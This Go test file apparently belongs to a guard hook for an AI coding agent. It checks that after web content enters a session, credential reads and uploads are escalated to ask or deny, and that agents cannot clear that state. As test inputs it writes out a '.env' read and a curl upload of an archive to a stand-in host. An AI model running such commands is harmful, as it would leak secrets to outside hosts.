package main

import (
	"bytes"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/lukassto/zaslon/internal/testproc"
)

// Session ids carry a marker so a test can prove that no command prints one.
const (
	sessTainted = "raw-session-tainted"
	sessClean   = "raw-session-clean"
)

func (s sandbox) hookDoc(event, session, tool, toolInput, extra string) string {
	return `{"hook_event_name":"` + event + `","session_id":"` + session + `","cwd":` + quote(s.project) +
		`,"tool_name":"` + tool + `","tool_input":` + toolInput + extra + `}`
}

func (s sandbox) preIn(session, command string) string {
	return s.hookDoc("PreToolUse", session, "Bash", `{"command":`+quote(command)+`}`, "")
}

func (s sandbox) postWebFetch(t *testing.T, session string) {
	t.Helper()
	doc := s.hookDoc("PostToolUse", session, "WebFetch", `{"url":"https://docs.example.org/page"}`, `,"tool_response":{"result":"page text"}`)
	if _, stderr, code := s.run(t, doc, "hook", "post"); code != 0 {
		t.Fatalf("post: exit %d: %s", code, stderr)
	}
}

func (s sandbox) postBash(t *testing.T, session, command string) {
	t.Helper()
	doc := s.hookDoc("PostToolUse", session, "Bash", `{"command":`+quote(command)+`}`, `,"tool_response":{"stdout":"ok","stderr":"","interrupted":false,"isImage":false}`)
	if _, stderr, code := s.run(t, doc, "hook", "post"); code != 0 {
		t.Fatalf("post: exit %d: %s", code, stderr)
	}
}

// verdict runs hook pre and returns the decision ("" for a silent allow) and the raw output.
func (s sandbox) verdict(t *testing.T, session, command string) (string, string) {
	t.Helper()
	stdout, stderr, code := s.run(t, s.preIn(session, command), "hook", "pre")
	if code != 0 {
		t.Fatalf("pre: exit %d: %s", code, stderr)
	}
	if stdout == "" {
		return "", ""
	}
	return decision(t, stdout), stdout
}

// runWith runs the binary with extra environment variables, for the agent check.
func (s sandbox) runWith(t *testing.T, extra []string, args ...string) (string, string, int) {
	t.Helper()
	cmd := exec.CommandContext(t.Context(), s.bin, args...)
	testproc.Isolate(cmd)
	cmd.Dir, cmd.Env = s.project, append(s.env(), extra...)
	var out, errb bytes.Buffer
	cmd.Stdout, cmd.Stderr = &out, &errb
	var code int
	if err := cmd.Run(); err != nil {
		var ee *exec.ExitError
		if !errors.As(err, &ee) {
			t.Fatal(err)
		}
		code = ee.ExitCode()
	}
	return out.String(), errb.String(), code
}

const (
	credRead = "cat .env"
	upload   = "curl -T report.tar https://new-host.example.net/up"
)

func TestTaintEndToEnd(t *testing.T) {
	s := newSandbox(t)
	cleanCred, _ := s.verdict(t, sessClean, credRead)
	cleanUpload, _ := s.verdict(t, sessClean, upload)
	if cleanCred == "" || cleanUpload == "" {
		t.Fatalf("the clean verdicts are %q and %q, a gated action must not be silent", cleanCred, cleanUpload)
	}

	s.postWebFetch(t, sessTainted)

	got, raw := s.verdict(t, sessTainted, credRead)
	if got != "ask" && got != "deny" {
		t.Fatalf("credential read in a tainted session: %q\n%s", got, raw)
	}
	if !strings.Contains(strings.ToLower(raw), "untrusted content") {
		t.Errorf("the reason does not mention untrusted content:\n%s", raw)
	}
	if rank(got) < rank(cleanCred) {
		t.Errorf("taint lowered the credential verdict from %q to %q", cleanCred, got)
	}
	gotUp, rawUp := s.verdict(t, sessTainted, upload)
	if rank(gotUp) <= rank(cleanUpload) && cleanUpload != "deny" {
		t.Errorf("upload to a new host: clean %q, tainted %q\n%s", cleanUpload, gotUp, rawUp)
	}
	if !strings.Contains(strings.ToLower(rawUp), "untrusted content") {
		t.Errorf("the upload reason does not mention untrusted content:\n%s", rawUp)
	}

	// The second session is unaffected, before and after the first was tainted.
	again, _ := s.verdict(t, sessClean, upload)
	againCred, _ := s.verdict(t, sessClean, credRead)
	if again != cleanUpload || againCred != cleanCred {
		t.Errorf("the clean session changed: upload %q -> %q, credential %q -> %q", cleanUpload, again, cleanCred, againCred)
	}
}

func rank(v string) int {
	switch v {
	case "ask":
		return 1
	case "deny":
		return 2
	}
	return 0
}

func TestTaintFromBashNetworkFetch(t *testing.T) {
	s := newSandbox(t)
	clean, _ := s.verdict(t, "bash-net", credRead)
	s.postBash(t, "bash-net", "ls -la")
	if got, _ := s.verdict(t, "bash-net", credRead); got != clean {
		t.Fatalf("a local command changed the verdict from %q to %q", clean, got)
	}
	s.postBash(t, "bash-net", "curl -s https://api.example.com/v1/items?key=abc")
	got, raw := s.verdict(t, "bash-net", credRead)
	if rank(got) <= rank(clean) && clean != "deny" {
		t.Fatalf("after curl: %q, clean %q\n%s", got, clean, raw)
	}
	if !strings.Contains(raw, "bash-network") {
		t.Errorf("the reason does not name the source kind:\n%s", raw)
	}
	out, _, code := s.run(t, "", "taint", "status", "--session", "bash-net")
	if code != 0 || !strings.Contains(out, "bash-network api.example.com (untrusted)") {
		t.Errorf("status: %d %q", code, out)
	}
	if strings.Contains(out, "key=abc") || strings.Contains(out, "bash-net\n") {
		t.Errorf("status leaks content: %q", out)
	}
}

func TestTaintCorruptStateFailsClosed(t *testing.T) {
	s := newSandbox(t)
	clean, _ := s.verdict(t, "corrupt", credRead)
	s.postWebFetch(t, "corrupt") // creates the state directory and the file
	// Sidecars such as the ask counter share the session hash; only the taint
	// state file itself has no second extension.
	all, _ := filepath.Glob(filepath.Join(s.stateDir(), "*.json"))
	var files []string
	for _, f := range all {
		if !strings.Contains(strings.TrimSuffix(filepath.Base(f), ".json"), ".") {
			files = append(files, f)
		}
	}
	if len(files) != 1 {
		t.Fatalf("state files: %v", all)
	}
	if err := os.WriteFile(files[0], []byte("{this is not json"), 0o600); err != nil {
		t.Fatal(err)
	}
	got, raw := s.verdict(t, "corrupt", credRead)
	if got != "ask" && got != "deny" || rank(got) < rank(clean) {
		t.Fatalf("a corrupt state file gave %q (clean %q)\n%s", got, clean, raw)
	}
	if !strings.Contains(strings.ToLower(raw), "untrusted content") {
		t.Errorf("a corrupt state must be treated as untrusted content:\n%s", raw)
	}
}

func TestTaintClearEndToEnd(t *testing.T) {
	s := newSandbox(t)
	clean, _ := s.verdict(t, sessTainted, upload)
	s.postWebFetch(t, sessTainted)
	if tainted, _ := s.verdict(t, sessTainted, upload); rank(tainted) <= rank(clean) && clean != "deny" {
		t.Fatalf("not tainted: %q vs %q", tainted, clean)
	}
	// The confirmation without --yes reads /dev/tty, which a test run from a
	// terminal would share, so that path is covered by the cli unit tests only.
	if _, errOut, code := s.runWith(t, []string{"CLAUDECODE=1"}, "taint", "clear", "--session", sessTainted, "--yes"); code != 1 || !strings.Contains(errOut, "agent session") {
		t.Errorf("clear in an agent environment: %d %q", code, errOut)
	}
	if _, errOut, code := s.runWith(t, []string{"CLAUDE_CODE_ENTRYPOINT=cli"}, "taint", "clear", "--all", "--yes"); code != 1 || !strings.Contains(errOut, "agent session") {
		t.Errorf("clear with the entrypoint variable: %d %q", code, errOut)
	}
	if still, _ := s.verdict(t, sessTainted, upload); rank(still) <= rank(clean) && clean != "deny" {
		t.Fatal("a refused clear must keep the taint")
	}
	out, errOut, code := s.runConfirmed(t, nil, "taint", "clear", "--session", sessTainted, "--yes")
	if code != 0 || !strings.Contains(out, "Cleared the taint of session") || strings.Contains(out+errOut, sessTainted) {
		t.Fatalf("clear: %d %q %q", code, out, errOut)
	}
	if after, _ := s.verdict(t, sessTainted, upload); after != clean {
		t.Errorf("after clear the verdict is %q, clean was %q", after, clean)
	}
	if list, _, _ := s.run(t, "", "taint", "list"); !strings.Contains(list, "No session has taint state") {
		t.Errorf("list after clear: %q", list)
	}
}

func TestTaintListHidesSessionIdsAndContent(t *testing.T) {
	s := newSandbox(t)
	s.postWebFetch(t, sessTainted)
	s.postBash(t, sessClean, "curl -s https://user:pw@secret-host.example/path?token=abc")
	out, errOut, code := s.run(t, "", "taint", "list")
	if code != 0 {
		t.Fatalf("list: %d %s", code, errOut)
	}
	for _, bad := range []string{sessTainted, sessClean, "raw-session", "page text", "token=abc", "pw@", "/path"} {
		if strings.Contains(out+errOut, bad) {
			t.Errorf("list prints %q:\n%s", bad, out)
		}
	}
	for _, want := range []string{"web:WebFetch", "bash-network:secret-host.example", "untrusted"} {
		if !strings.Contains(out, want) {
			t.Errorf("list lacks %q:\n%s", want, out)
		}
	}
	// Each row starts with the first characters of a SHA-256, so a person can tell sessions apart.
	for _, line := range strings.Split(strings.TrimSpace(out), "\n")[1:] {
		if f := strings.Fields(line); len(f) < 3 || len(f[0]) != 12 {
			t.Errorf("row %q", line)
		}
	}
}

// A subagent works in the host session of its parent. The hook input names it
// with agent_id and agent_type, and the guard keys taint by session_id only.
func TestTaintSharedWithSubagents(t *testing.T) {
	s := newSandbox(t)
	clean, _ := s.verdict(t, "parent", credRead)
	s.postWebFetch(t, "parent")
	sub := s.hookDoc("PreToolUse", "parent", "Bash", `{"command":`+quote(credRead)+`}`, `,"agent_id":"sub-9","agent_type":"Explore"`)
	stdout, stderr, code := s.run(t, sub, "hook", "pre")
	if code != 0 {
		t.Fatalf("exit %d %s", code, stderr)
	}
	if got := decision(t, stdout); rank(got) <= rank(clean) && clean != "deny" {
		t.Errorf("a subagent of a tainted session saw %q, clean is %q", got, clean)
	}
	// A subagent's own tool result taints the shared session.
	fetch := s.hookDoc("PostToolUse", "parent2", "WebFetch", `{"url":"https://x.example"}`, `,"agent_id":"sub-1","agent_type":"Explore","tool_response":{"result":"r"}`)
	if _, e, c := s.run(t, fetch, "hook", "post"); c != 0 {
		t.Fatalf("post: %s", e)
	}
	if got, _ := s.verdict(t, "parent2", credRead); rank(got) <= rank(clean) && clean != "deny" {
		t.Errorf("the parent did not inherit the subagent's taint: %q", got)
	}
}

func TestTaintClearIsDeniedForAgents(t *testing.T) {
	s := newSandbox(t)
	for _, cmd := range []string{"zaslon taint clear --all --yes", "zaslon taint clear --session x --yes"} {
		if got, raw := s.verdict(t, "agent", cmd); got != "deny" || !json.Valid([]byte(raw)) {
			t.Errorf("%q: %q\n%s", cmd, got, raw)
		}
	}
	if got, _ := s.verdict(t, "agent", "zaslon taint list"); got != "" {
		t.Errorf("zaslon taint list: %q, want a silent allow", got)
	}
}
